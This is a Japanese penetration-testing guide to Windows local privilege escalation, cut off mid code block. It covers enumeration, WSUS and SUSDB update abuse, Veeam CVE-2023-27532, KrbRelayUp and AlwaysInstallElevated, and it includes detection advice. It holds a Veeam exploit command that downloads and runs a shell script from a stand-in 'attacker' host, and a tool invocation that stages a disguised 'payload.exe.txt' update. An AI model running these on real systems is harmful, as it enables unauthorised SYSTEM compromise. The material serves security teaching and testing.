# <span class="translation-source-anchor" id="windows-local-privilege-escalation"></span>Windowsのローカル権限昇格

{{#include ../../banners/hacktricks-training.md}}

### <span class="translation-source-anchor" id="best-tool-to-look-for-windows-local-privilege-escalation-vectors-winpeas"></span>**Windows のローカル権限昇格ベクトルを探すのに最適なツール:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

このページでは、いくつかの基本的なガイドをもとに、Windowsの権限昇格に関する一般的な手法をまとめています。<sup>[[1]](#references)[[3]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[11]](#references)</sup> 実践的な列挙の手順は、コミュニティのワークショップやチェックリストも参考にしています。<sup>[[4]](#references)[[9]](#references)[[10]](#references)</sup>過去の攻撃手法に関する資料には、Windowsの権限昇格を扱ったDerbyConの発表も含まれます。<sup>[[5]](#references)</sup>

要点を簡潔に確認するには、[ローカル権限昇格のチェックリスト](../checklist-windows-privilege-escalation.md)を参照してください。

## <span class="translation-source-anchor" id="initial-windows-theory"></span>Windowsの基礎理論

### <span class="translation-source-anchor" id="access-tokens"></span>アクセストークン

**Windowsのアクセストークンについて知らない場合は、続ける前に次のページを読んでください：**


{{#ref}}
access-tokens.md
{{#endref}}

### <span class="translation-source-anchor" id="acls---daclssaclsaces"></span>ACL - DACL/SACL/ACE

**ACL（DACL/SACL/ACE）の詳細については、次のページを確認してください：**


{{#ref}}
acls-dacls-sacls-aces.md
{{#endref}}

### <span class="translation-source-anchor" id="integrity-levels"></span>整合性レベル

**Windowsの整合性レベルについて知らない場合は、続ける前に次のページを読んでください：**


{{#ref}}
integrity-levels.md
{{#endref}}

## <span class="translation-source-anchor" id="windows-security-controls"></span>Windowsのセキュリティ制御

Windowsには、**システムの列挙**や実行ファイルの起動を妨げたり、さらには**アクティビティを検知したりする**要素がいくつかあります。権限昇格の列挙を始める前に、次の**ページ**を**読み**、これらの**防御** **メカニズム**をすべて**列挙**してください：


{{#ref}}
../authentication-credentials-uac-and-efs/
{{#endref}}

物理アクセスがあれば、オフラインでのUEFI NVRAM編集から、起動前DMAを経て、Windowsの`SYSTEM`メモリを書き換える一連の攻撃につなげることもできます：

{{#ref}}
../../hardware-physical-access/firmware-analysis/uefi-ifr-nvram-security-setting-patching.md
{{#endref}}

### <span class="translation-source-anchor" id="admin-protection--uiaccess-silent-elevation"></span>Admin Protection / UIAccessによるサイレントな昇格

`RAiLaunchAdminProcess`経由で起動したUIAccessプロセスは、AppInfoのセキュアパス検証を回避すると、プロンプトなしで高整合性レベル（High IL）に到達するために悪用される可能性があります。UIAccess/Admin Protectionの専用バイパス手順はこちらを確認してください：

{{#ref}}
uiaccess-admin-protection-bypass.md
{{#endref}}

セキュアデスクトップのアクセシビリティに関するレジストリ伝播を悪用すると、任意のSYSTEMレジストリ書き込み（RegPwn）が可能です：<sup>[[18]](#references)</sup>

{{#ref}}
secure-desktop-accessibility-registry-propagation-regpwn.md
{{#endref}}

最近のWindowsビルドでは、特権を持つローカルNTLM認証が再利用されたSMB TCP接続を介してリフレクトされる、**SMBの任意ポート**を利用したLPE攻撃経路も導入されています：

{{#ref}}
local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="system-info"></span>システム情報

既存のPowerShellセッションからローカル情報を収集する方法については、[.NETを使ったWindowsの列挙](../basic-powershell-for-pentesters/dotnet-enumeration.md)を参照してください。これらの例は、別の列挙用実行ファイルを起動せずに、以下の確認項目を補完します。

### <span class="translation-source-anchor" id="version-info-enumeration"></span>バージョン情報の列挙

Windowsのバージョンに既知の脆弱性がないか確認してください（適用済みのパッチも確認してください）。

```bash
systeminfo
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" #Get only that information
wmic qfe get Caption,Description,HotFixID,InstalledOn #Patches
wmic os get osarchitecture || echo %PROCESSOR_ARCHITECTURE% #Get system architecture
```

```bash
[System.Environment]::OSVersion.Version #Current OS version
Get-WmiObject -query 'select * from win32_quickfixengineering' | foreach {$_.hotfixid} #List all patches
Get-Hotfix -description "Security update" #List only "Security Update" patches
```

### <span class="translation-source-anchor" id="version-exploits"></span>バージョン別エクスプロイト

この[サイト](https://msrc.microsoft.com/update-guide/vulnerability)は、Microsoftのセキュリティ脆弱性に関する詳細情報を検索するのに便利です。このデータベースには4,700件を超えるセキュリティ脆弱性が掲載されており、Windows環境がさらす**膨大な攻撃対象領域**を示しています。

**システム上で**

- _post/windows/gather/enum_patches_
- _post/multi/recon/local_exploit_suggester_
- [_watson_](https://github.com/rasta-mouse/Watson)
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) _（Winpeasにはwatsonが組み込まれています）_
- [_winpeas_](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) — OSビルド、インストール済み更新プログラム、および該当する可能性のあるアドバイザリを一覧表示します。結果が適用可能と判断する前に、正確な製品と後続の更新プログラムを確認してください。

バージョン固有のローカルエクスプロイトを調べる際は、OSのアーキテクチャだけでなく、**実行中プロセスのアーキテクチャ**も確認してください。64ビット版Windowsでは、32ビットプロセスは[WOW64ファイルシステムリダイレクト](https://learn.microsoft.com/en-us/windows/win32/winprog64/file-system-redirector)の対象となります。`%windir%\System32`は通常、32ビットシステムディレクトリに解決されますが、`%windir%\Sysnative`を使うと、そのプロセスからネイティブのシステムディレクトリにアクセスできます。このエイリアスは64ビットプロセスでは利用できません。OSビルドやKB未適用の候補だけでは、悪用可能であることの証明にはなりません。実行中のビルド、インストール済みまたは後続の更新プログラム、プロセスのアーキテクチャ、およびエクスプロイトの前提条件を、該当する問題の[Microsoftセキュリティ情報](https://learn.microsoft.com/en-us/security-updates/securitybulletins/2016/ms16-032)と照らし合わせてください。

サービスのメモリ破損の例については、[クライアントが制御するMIDI共有メモリリングのオフセット](../../binary-exploitation/array-indexing.md#client-controlled-shared-memory-ring-positions)を参照してください。公開されているスタックオフセットは、テスト済みビルドにのみ適用されます。`LOCAL SERVICE`への到達と、その後の`SYSTEM`への昇格を行う[SeImpersonate/EfsPotato](roguepotato-and-printspoofer.md)の手順は別のものです。<sup>[[44]](#references)</sup>

**システム情報をローカルで確認**

- [https://github.com/AonCyberLabs/Windows-Exploit-Suggester](https://github.com/AonCyberLabs/Windows-Exploit-Suggester)
- [https://github.com/bitsadmin/wesng](https://github.com/bitsadmin/wesng)

**エクスプロイトのGitHubリポジトリ：**

- [https://github.com/nomi-sec/PoC-in-GitHub](https://github.com/nomi-sec/PoC-in-GitHub)
- [https://github.com/abatchy17/WindowsExploits](https://github.com/abatchy17/WindowsExploits)
- [https://github.com/SecWiki/windows-kernel-exploits](https://github.com/SecWiki/windows-kernel-exploits)

### <span class="translation-source-anchor" id="environment"></span>環境

環境変数に認証情報やJuicy関連の情報が保存されているか？

```bash
set
dir env:
Get-ChildItem Env: | ft Key,Value -AutoSize
```

### <span class="translation-source-anchor" id="powershell-history"></span>PowerShellの履歴

```bash
ConsoleHost_history #Find the PATH where is saved

type %userprofile%\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type C:\Users\swissky\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadline\ConsoleHost_history.txt
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
cat (Get-PSReadlineOption).HistorySavePath
cat (Get-PSReadlineOption).HistorySavePath | sls passw
```

書き込み可能な[PowerShellプロファイル](../basic-powershell-for-pentesters/#powershell-profile-startup-injection)は、別の起動時実行の手掛かりです。権限昇格の手段と判断する前に、より高い権限を持つユーザーが実際にそのプロファイルを読み込むか確認してください。

### <span class="translation-source-anchor" id="powershell-transcript-files"></span>PowerShellのトランスクリプトファイル

有効化する方法については[https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/](https://sid-500.com/2017/11/07/powershell-enabling-transcription-logging-by-using-group-policy/)をご覧ください

```bash
#Check is enable in the registry
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\Transcription
dir C:\Transcripts

#Start a Transcription session
Start-Transcript -Path "C:\transcripts\transcript0.txt" -NoClobber
Stop-Transcript
```

`C:\Transcripts`はあくまで例です。[PowerShellのトランスクリプトポリシー](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_group_policy_settings#turn-on-powershell-transcription)では、通常、各ユーザーのDocumentsフォルダーに書き込まれますが、`OutputDirectory`設定または`Start-Transcript -OutputDirectory`を使うと、ファイルを共有フォルダーや隠しフォルダーにリダイレクトできます。トランスクリプトを確認する前に、実効出力パスとファイルのACLを確認してください。コマンドの引数や出力（認証情報を含む場合があります）が記録されている可能性があります。読み取り可能なトランスクリプトは、その内容から利用可能な高権限のIDが判明し、そのIDで該当するコンテキストにログオンできる場合に限り、調査の手掛かりとなります。

### <span class="translation-source-anchor" id="powershell-module-logging"></span>PowerShell モジュールのログ記録

PowerShell パイプラインの実行の詳細が記録されます。実行されたコマンド、コマンドの呼び出し、およびスクリプトの一部が含まれます。ただし、実行の詳細や出力結果が完全には記録されない場合があります。

これを有効にするには、ドキュメントの「トランスクリプト ファイル」セクションの手順に従い、**「PowerShell のモジュール ログ」** を **「PowerShell のトランスクリプト」** の代わりに選択してください。

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ModuleLogging
```

PowerShell ログの直近15件のイベントを表示するには、次のコマンドを実行します。

```bash
Get-WinEvent -LogName "windows Powershell" | select -First 15 | Out-GridView
```

### <span class="translation-source-anchor" id="powershell-script-block-logging"></span>PowerShell の**スクリプト ブロックのログ記録**

スクリプト実行のアクティビティ全体と完全な内容が記録され、コードの各ブロックが実行時に記録されます。このプロセスでは、各アクティビティの包括的な監査証跡が保持されるため、フォレンジック調査や悪意のある動作の分析に役立ちます。実行時にすべてのアクティビティを記録することで、プロセスに関する詳細な情報が得られます。

```bash
reg query HKCU\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKCU\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
reg query HKLM\Wow6432Node\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging
```

スクリプト ブロックのログ イベントは、Windows イベント ビューアーの次のパスで確認できます。**アプリケーションとサービスのログ > Microsoft > Windows > PowerShell > Operational**。\
直近20件のイベントを表示するには、次のコマンドを使用します。

```bash
Get-WinEvent -LogName "Microsoft-Windows-Powershell/Operational" | select -first 20 | Out-Gridview
```

### <span class="translation-source-anchor" id="internet-settings"></span>インターネット設定

```bash
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
reg query "HKLM\Software\Microsoft\Windows\CurrentVersion\Internet Settings"
```

### <span class="translation-source-anchor" id="drives"></span>ドライブ

```bash
wmic logicaldisk get caption || fsutil fsinfo drives
wmic logicaldisk get caption,description,providername
Get-PSDrive | where {$_.Provider -like "Microsoft.PowerShell.Core\FileSystem"}| ft Name,Root
```

## WSUS

先のガイダンスでは、リスクを次のように要約していました。

更新プログラムが http**S** ではなく http を使用して要求される場合、システムが侵害される可能性があります。

HTTP の WSUS エンドポイントは、更新メタデータの傍受を調査する手掛かりとなります。悪用の可否は、クライアントがその WSUS サーバーを使用しているか、攻撃者がそのトラフィックを傍受または制御できるか、さらにクライアントの更新プログラムに対する信頼設定とインストール ポリシーにも左右されます。URL だけではコード実行が可能であるとは判断できません。[Microsoft は WSUS メタデータに TLS を使用することを推奨しています](https://learn.microsoft.com/en-us/windows-server/administration/windows-server-update-services/deploy/2-configure-wsus)。

まず、次のコマンドを cmd で実行し、ネットワークで非 SSL の WSUS 更新が使用されているかどうかを確認します。

```
reg query HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate /v WUServer
```

または、PowerShell で次のコマンドを実行します。

```
Get-ItemProperty -Path HKLM:\Software\Policies\Microsoft\Windows\WindowsUpdate -Name "WUServer"
```

次のような応答が返ってきた場合：

```bash
HKEY_LOCAL_MACHINE\Software\Policies\Microsoft\Windows\WindowsUpdate
      WUServer    REG_SZ    http://xxxx-updxx.corp.internal.com:8535
```
```bash
WUServer     : http://xxxx-updxx.corp.internal.com:8530
PSPath       : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows\windowsupdate
PSParentPath : Microsoft.PowerShell.Core\Registry::HKEY_LOCAL_MACHINE\software\policies\microsoft\windows
PSChildName  : windowsupdate
PSDrive      : HKLM
PSProvider   : Microsoft.PowerShell.Core\Registry
```

また、`HKLM\Software\Policies\Microsoft\Windows\WindowsUpdate\AU /v UseWUServer` または `Get-ItemProperty -Path hklm:\software\policies\microsoft\windows\windowsupdate\au -name "usewuserver"` が `1` と等しい場合。

元の適用条件の説明は次のとおりでした。

その場合、**悪用可能です。** 最後のレジストリ値が 0 の場合、WSUS エントリは無視されます。

`UseWUServer` が `1` の場合、Windows Update は構成済みのイントラネットサービスを使用します。これは HTTP 傍受経路の前提条件を確認するものですが、傍受、悪意のある更新プログラムの受け入れ、または昇格された権限でのインストールが可能であることを証明するものではありません。`0` の場合、このポリシーでは、構成されたこの WSUS エンドポイントは選択されません。

これらの脆弱性を悪用するには、[Wsuxploit](https://github.com/pimps/wsuxploit)、[pyWSUS ](https://github.com/GoSecure/pywsus)などのツールを使用できます。これらは、非 SSL の WSUS トラフィックに「偽の」更新プログラムを挿入するための、MiTM 攻撃用に武器化されたエクスプロイトスクリプトです。

調査内容はこちらをご覧ください：

{{#file}}
CTX_WSUSpect_White_Paper (1).pdf
{{#endfile}}

**WSUS CVE-2020-1013**

[**レポート全文はこちら**](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)。<sup>[[33]](#references)</sup>\
基本的に、これはこのバグが悪用する脆弱性です：

> ローカルユーザーのプロキシを変更でき、Windows Update が Internet Explorer の設定で構成されたプロキシを使用する場合、ローカルで[PyWSUS](https://github.com/GoSecure/pywsus)を実行して自身のトラフィックを傍受し、資産上で昇格されたユーザーとしてコードを実行できます。
>
> さらに、WSUS サービスは現在のユーザーの設定を使用するため、そのユーザーの証明書ストアも使用します。WSUS のホスト名を使って自己署名証明書を生成し、その証明書を現在のユーザーの証明書ストアに追加すれば、HTTP と HTTPS の両方の WSUS トラフィックを傍受できます。WSUS には、証明書に対して TOFU（初回使用時の信頼）型の検証を行う HSTS のような仕組みはありません。提示された証明書がユーザーによって信頼され、正しいホスト名を持っていれば、サービスはそれを受け入れます。

ツール[**WSUSpicious**](https://github.com/GoSecure/wsuspicious)を使ってこの脆弱性を悪用できます（公開され次第）。

### <span class="translation-source-anchor" id="wsus-administrator-controlled-updates"></span>WSUS 管理者が制御する更新プログラム

現在の ID に WSUS サーバー上で更新プログラムを**公開および承認する**権限がある場合、別の経路が成立します。サーバーの `WSUS Administrators` グループへの実効的な所属状況と、委任された WSUS 権限を確認し、承認済みの更新プログラムを受け取るクライアントコンピューターグループを特定します。[Microsoft は、更新プログラムの承認に WSUS Administrator 権限を要求しています](https://learn.microsoft.com/en-us/powershell/module/updateservices/approve-wsusupdate)。また、[公開に関する信頼関係を文書化しており](https://learn.microsoft.com/en-us/previous-versions/windows/desktop/bb902479%28v%3Dvs.85%29)、クライアントはローカルで公開されたコンテンツに使用される署名証明書を信頼する必要があります。これを権限昇格の経路とみなす前に、対象の更新プログラムに署名があり、受け入れられること、対象に適用可能であること、そしてより高い権限のコンテキストでインストールされることを確認してください。HTTP の `WUServer` 値やグループ名だけでは、これらの条件が満たされているとは言えません。

### <span class="translation-source-anchor" id="susdb-custom-update-abuse-unsigned-payloads-via-txtesd"></span>SUSDB のカスタム更新プログラムの悪用：`.txt`/`.esd` 経由の未署名ペイロード

これは HTTP WSUS 接続の傍受とは異なる信頼境界の不備です。前提条件となるのは、カスタム更新プログラムを公開および承認するために必要な、**WSUS データベース（`SUSDB`）のストアドプロシージャへの十分なアクセス権**です。実用的な侵入経路の一つは、上流 WSUS のコンピューターアカウントを、中継先となる `SUSDB` をホストする別の MSSQL サーバーへリレーすることです。正確な前提条件は環境によって異なります。そのため、SQL 管理者権限があると決めつけずに、まず `EXECUTE` 権限を列挙してください。<sup>[[38]](#references)[[39]](#references)</sup>

HTTP/8530からLDAP、SMB、またはAD CSへWSUSクライアント認証を中継する別の攻撃経路については、[WSUS HTTPを悪用したNTLMリレー](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#abusing-wsus-http-8530-for-ntlm-relay-to-ldapsmbad-cs-esc8)を参照してください。

#### <span class="translation-source-anchor" id="confirm-the-external-database-relay-and-procedure-rights"></span>外部データベースへのリレーとプロシージャ権限を確認する

WSUSが外部SQL Serverを使用する環境では、まずWSUSサーバーアカウントがデータベースに認証できるか、またNTLMリレーがそのリスナーに到達するかを確認します。直接のテーブル書き込みが拒否されても、サーバーのSQLロールによって更新公開用プロシージャが利用できる場合があります。`UPDATE`による`SUSDB`への書き込みに失敗しても、更新の公開が阻止されているとは限りません。カスタム更新を試みる前に、承認されたSQLセッションで有効なID、ロールメンバーシップ、プロシージャ権限を確認してください。<sup>[[38]](#references)</sup>

```sql
USE SUSDB;
SELECT ORIGINAL_LOGIN() AS LoginName, USER_NAME() AS DatabaseUser;
SELECT IS_ROLEMEMBER('webService') AS IsWebServiceRoleMember;
SELECT * FROM sys.fn_my_permissions('dbo.spImportUpdate', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSaveXmlFragment', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spSetBatchURL', 'OBJECT');
SELECT * FROM sys.fn_my_permissions('dbo.spDeployUpdate', 'OBJECT');
```

有効な更新メタデータを再構築する際には、実際のプロシージャ定義とインストール済みの`SoftwareDistributionPackage.xsd`が役立ちます。バンドルの親とペイロードの子には、それぞれ`UpdateIdentity`（フラグメント型`1`）、`LocalizedProperties`（`4`）、`ExtendedProperties`（`2`）が必要です。各`spImportUpdate`呼び出しから返されるローカルのリビジョンIDを記録し、バンドルの関連付け、ダイジェスト、サイズ、コンテンツURL、リビジョンの整合性を保ちます。これは状態を伴う公開ワークフローであるため、ストアドプロシージャの呼び出しが1回成功しただけでは、クライアント側で実行された証拠にはなりません。<sup>[[38]](#references)</sup>

#### <span class="translation-source-anchor" id="build-target-and-approve-the-update"></span>更新プログラムを作成、ターゲット設定し、承認する

カスタム更新のワークフローでは、正規のWSUSプロシージャを制限付きの公開APIとして使用します。主な状態遷移は次のとおりです。<sup>[[38]](#references)</sup>

| ステージ | 関連するストアドプロシージャ |
| --- | --- |
| 更新メタデータをインポートする | `spImportUpdate` |
| 前提条件、ローカライズ済み、拡張XMLフラグメントを保存する | `spSaveXMLFragment` |
| コンテンツダイジェストを攻撃者が制御するURLに関連付ける | `spSetBatchURL` |
| コンピューターグループを列挙または作成し、クライアントを追加する | `spGetAllTargetGroups`, `spCreateTargetGroup`, `spGetComputerTargetByName`, `spAddComputerToTargetGroup` |
| そのグループに対してインストールを承認する | `spDeployUpdate`を`@actionID = 0`および`@isAssigned = 1`で実行する |

ファイル名、ダイジェスト、サイズ、`CommandLineInstallation`ハンドラーは、インポートしたメタデータ／フラグメント全体で一致している必要があります。コンテンツURLとターゲットグループを割り当てた後の最終承認は、次のようになります。例のGUIDを再利用せず、新しい更新、グループ、デプロイメントの識別子を使用してください。<sup>[[38]](#references)[[39]](#references)</sup>

```sql
EXEC spDeployUpdate
  @updateID = '<update-guid>', @revisionNumber = 1,
  @actionID = 0, @targetGroupID = '<group-guid>',
  @isAssigned = 1, @deadline = '<yyyy-mm-dd hh:mm:ss>',
  @adminName = 'Administrator';
```

#### <span class="translation-source-anchor" id="extension-driven-signature-bypass"></span>拡張機能を利用した署名バイパス

WSUSは通常、任意の未署名実行可能コンテンツを拒否します。ただし`C:\Program Files\Update Services\Services\Microsoft.UpdateServices.ContentSyncAgent.dll`、.NET の `VerifyFile` パスでは、指定されたファイル名が `.txt` または `.esd` で終わる場合、証明書チェックのフラグが false に設定されます。その結果、バイト列がテキストまたは正規の ESD イメージであることを事前に確認せずに、`CheckCertificateSignature` がスキップされます。したがって、変更されていない PE ファイルでも、たとえば `payload.exe.txt` という名前にすればコンテンツ検証を通過し、その後、更新プログラムのコマンドラインインストールハンドラーによって起動される可能性があります。これはポリシーと型の混同によるバグであり、署名の偽造ではありません。<sup>[[39]](#references)</sup>

```csharp
bool checkSignature = true;
if (fileName.EndsWith(".txt") || fileName.EndsWith(".esd"))
    checkSignature = false;
if (checkSignature)
    CheckCertificateSignature(/* downloaded file */);
```

#### <span class="translation-source-anchor" id="bits-compatible-staging-and-automation"></span>BITS 互換のステージングと自動化

`spDeployUpdate` を呼び出すと、WSUS が登録済みのコンテンツを取得します。配信元は BITS の HTTP 要件を満たす必要があります。URL に到達できるだけでは不十分です。転送では最初に `HEAD`/`GET` のフローが実行され、バイト範囲リクエストも使用されるためです。Range をサポートしないサーバーでは、BITS に Range プロトコルヘッダーが必要であることを示す WSUS 同期の `EventId=364` が発生します。<sup>[[39]](#references)</sup>

研究用 PoC [NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious) は、インポート／フラグメント／URL／グループ／デプロイの一連の処理に必要な SQL を生成し、その実行用に改変した MSSQL クライアントを含み、コンテンツのステージング用に `BitsWebServer.py` を同梱しています。最小限の、許可されたラボ環境での実行例は次のとおりです。<sup>[[40]](#references)</sup>

```bash
python3 NotWSUSpicious.py \
  --wsusHostname wsus.lab.local \
  --updateFileURL 'http://payload.lab.local:8443/payload.exe.txt' \
  --updateName SecurityUpdate \
  --updateFilePath /payloads/payload.exe.txt \
  --updateArguments '' \
  --computerGroup TestGroup \
  --targetComputer workstation.lab.local
python3 BitsWebServer.py
```

#### <span class="translation-source-anchor" id="unattended-execution-and-retry-persistence"></span>無人実行と再試行による永続化

クライアント側でユーザーの操作が必要かどうかは、ポリシーによって異なります。`Computer Configuration > Administrative Templates > Windows Components > Windows Update > Configure Automatic Updates`、オプション `4 - Auto download and schedule install` を選択すると、承認済みの更新プログラムが、ユーザーの手動選択なしに、設定されたスケジュールに従ってダウンロードおよびインストールされます。承認済みの更新プログラムは、ユーザーが手動で選択しなくても、設定されたスケジュールに従ってダウンロードおよびインストールされます。テストでは、更新が失敗／未完了のままになったペイロードは、コールバックプロセスの終了直後に再び提示されました。そのため、再試行動作が繰り返し実行される永続化につながる可能性があります。クライアントに更新失敗の状態が表示されるため、目立ちやすい点には注意が必要です。<sup>[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="detection-and-hardening-pivots"></span>検出と強化の着眼点

この一連の手口について、サーバー側とクライアント側で有用な調査の着眼点を以下に示します。<sup>[[39]](#references)</sup>

- `SUSDB` での `spCreateTargetGroup`、`spSetBatchURL`、`spDeployUpdate` の実行を監査し、新規のターゲットグループ、外部コンテンツ配信元、`.txt`/`.esd` の更新ペイロード、予期しないプリンシパル（特にコンピューターアカウント以外）によるデプロイを調査します。
- `C:\Program Files\Update Services\LogFiles` を確認し、`ContentSyncAgent`、`FileVerified`、誤記された `FileVerficationFailed`、および `EventId=364` を調べます。検証結果を拡張子およびコンテンツのマジックナンバーと照合し、拡張子だけを信用しないでください。
- Windows Update のインストールが繰り返し失敗・再試行されていないか、また、`.txt` または `.esd` という名前のコンテンツから PE が実行されたり、予期しない子プロセスやネットワークアクティビティが発生したりしていないかを調査します。
- サポートされている場合は、データベースサービスで認証の拡張保護を必須にし、データベースへのネットワークアクセスを WSUS サーバーと許可された管理システムに制限します。カスタム更新手順に対する `EXECUTE` 権限は最小限に抑え、監査してください。

## <span class="translation-source-anchor" id="third-party-auto-updaters-and-agent-ipc-local-privesc"></span>サードパーティ製自動更新ツールとエージェントの IPC（ローカル権限昇格）

多くの企業向けエージェントは、localhost の IPC インターフェイスと、特権を持つ更新チャネルを公開しています。登録先を攻撃者のサーバーに誘導でき、更新ツールが不正なルート CA や弱い署名者チェックを信頼する場合、ローカルユーザーは悪意のある MSI を配信し、SYSTEM サービスにインストールさせることができます。一般化された手法（Netskope stAgentSvc のチェーン（CVE-2025-0309）に基づく）はこちらを参照してください:


{{#ref}}
abusing-auto-updaters-and-ipc.md
{{#endref}}

## <span class="translation-source-anchor" id="veeam-backup--replication-cve-2023-27532-system-via-tcp-9401"></span>Veeam Backup & Replication CVE-2023-27532（TCP 9401 経由で SYSTEM 権限）

バージョン固有の元の説明と偵察に関する注記は次のとおりです:

Veeam B&R < `11.0.1.1261` は、**TCP/9401** 上でローカルホストサービスを公開しており、攻撃者が制御するメッセージを処理するため、**NT AUTHORITY\SYSTEM** として任意のコマンドを実行できます。<sup>[[12]](#references)</sup>

- **偵察**: リスナーとバージョンを確認します。例: `netstat -ano | findstr 9401` および `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion`。

Veeam Backup & Replication と Cloud Connect は、コアバックアップサービスを標準で**TCP/9401**上で使用します。[Veeam のアドバイザリ](https://www.veeam.com/kb4424)には、バックアップネットワークの境界内で、認証なしに暗号化された構成データベースの認証情報が開示されることが記載されています。別の公開 PoC では、**NT AUTHORITY\SYSTEM** としてコマンドを実行する経路が示されています。<sup>[[12]](#references)</sup> サービスがローカルホスト以外にもバインドされている可能性があるため、実際のアドレスと PID を確認してください。

- **偵察**: TCP/9401 が `Veeam.Backup.Service.exe` に属していることを確認し、インストール済み製品とパッチのメタデータを調べます。`netstat -ano | findstr 9401` と `(Get-Item "C:\Program Files\Veeam\Backup and Replication\Backup\Veeam.Backup.Shell.exe").VersionInfo.FileVersion` は手掛かりであり、パッチ適用状況の完全な確認にはなりません。
- **修正済みの最低バージョン**: Veeam は、最初の修正版として **11a build 11.0.1.1261 P20230227** と **12 build 12.0.0.1420 P20230223** を挙げています。それ以前のリリースは影響を受けます。4 部構成のファイルバージョンだけでは、同じビルド番号の未修正のベースビルドと後続のパッチを区別できません。境界となるビルドを修正済みと判断する前に、パッチ識別子を[ベンダーのビルド履歴](https://www.veeam.com/kb2680)と照合してください。
- **エクスプロイト**: `VeeamHax.exe` などの PoC を必要な Veeam DLL とともに同じディレクトリに置き、ローカルソケット経由で SYSTEM 権限のペイロードを実行します:

```powershell
.\VeeamHax.exe --cmd "powershell -ep bypass -c \"iex(iwr http://attacker/shell.ps1 -usebasicparsing)\""
```

このサービスは SYSTEM 権限でコマンドを実行します。

引用した PoC は、追加の前提条件が満たされる場合に SYSTEM 権限でコマンドを実行できることを示しています。ベンダーのアドバイザリでは、認証情報の開示に関する問題が説明されています。

## KrbRelayUp

デフォルト環境に関する元の説明は次のとおりです:

特定の条件下で、Windows の**ドメイン**環境に**ローカル権限昇格**の脆弱性が存在します。この条件には、**LDAP 署名が強制されていない**環境、ユーザーに**リソースベースの制約付き委任（RBCD）** を構成する自己権限があること、およびユーザーがドメイン内にコンピューターを作成できることが含まれます。重要なのは、これらの**要件**が**デフォルト設定**で満たされることです。

適切な COM サーバーが認証を行い、中継されたプリンシパルが対象オブジェクトへの権限を持つ場合、ローカル Kerberos リレーによって、低い権限でのログオンから特権を要するディレクトリへの書き込みに至ることがあります。[KrbRelay のドキュメント](https://github.com/cube0x0/KrbRelay)には、RBCD と `msDS-KeyCredentialLink`（シャドウ資格情報）を使った LDAP 書き込みの両方が記載されています。KrbRelayUp は、これらの経路の一部を自動化します。RBCD のチェーンには、該当する委任設定と対象オブジェクトへの権限が必要です。一方、シャドウ資格情報のチェーンには、キー資格情報を書き込む権限と、証明書認証経路をサポートする KDC が必要です。どちらの経路も、ドメインに参加しているだけで成立するわけではありません。

実際の DC の[LDAP 署名](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-signing)と[LDAPS チャネルバインディング](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/ldap-channel-binding)のポリシーを確認してください。さらに、中継された ID のオブジェクト ACL と、選択した COM クラスの認証レベルおよび偽装レベルも確認してください。呼び出し元のログオンの種類と資格情報のコンテキストが重要です。WinRM セッションは、対話型ログオンや新しい資格情報を使ったログオンとは異なる動作をする場合があります。ファイアウォール／OXID のルーティングや、インストール済みの更新プログラムによっても結果が変わることがあります。許容的なポリシーや一致する ACL はレビュー対象として扱ってください。受動的な列挙によって、COM の強制、リレー認証、ディレクトリへの書き込みを引き起こしてはなりません。マシンアカウントのシャドウ資格情報からマシンチケットを取得できる場合があります。また、そのアカウントに必要なディレクトリ複製権限がある場合に限り、別途 DCSync を実行できる可能性があります。

**エクスプロイトを見つける** [**https://github.com/Dec0ne/KrbRelayUp**](https://github.com/Dec0ne/KrbRelayUp)

攻撃の流れについて詳しくは、[https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation/)<sup>[[36]](#references)</sup>を確認してください

## AlwaysInstallElevated

これら2つのレジスタが**有効**（値が**0x1**）**の場合**、任意の権限のユーザーが**インストール** （実行）できる `*.msi` ファイルは、NT AUTHORITY\\**SYSTEM** として実行されます。

```bash
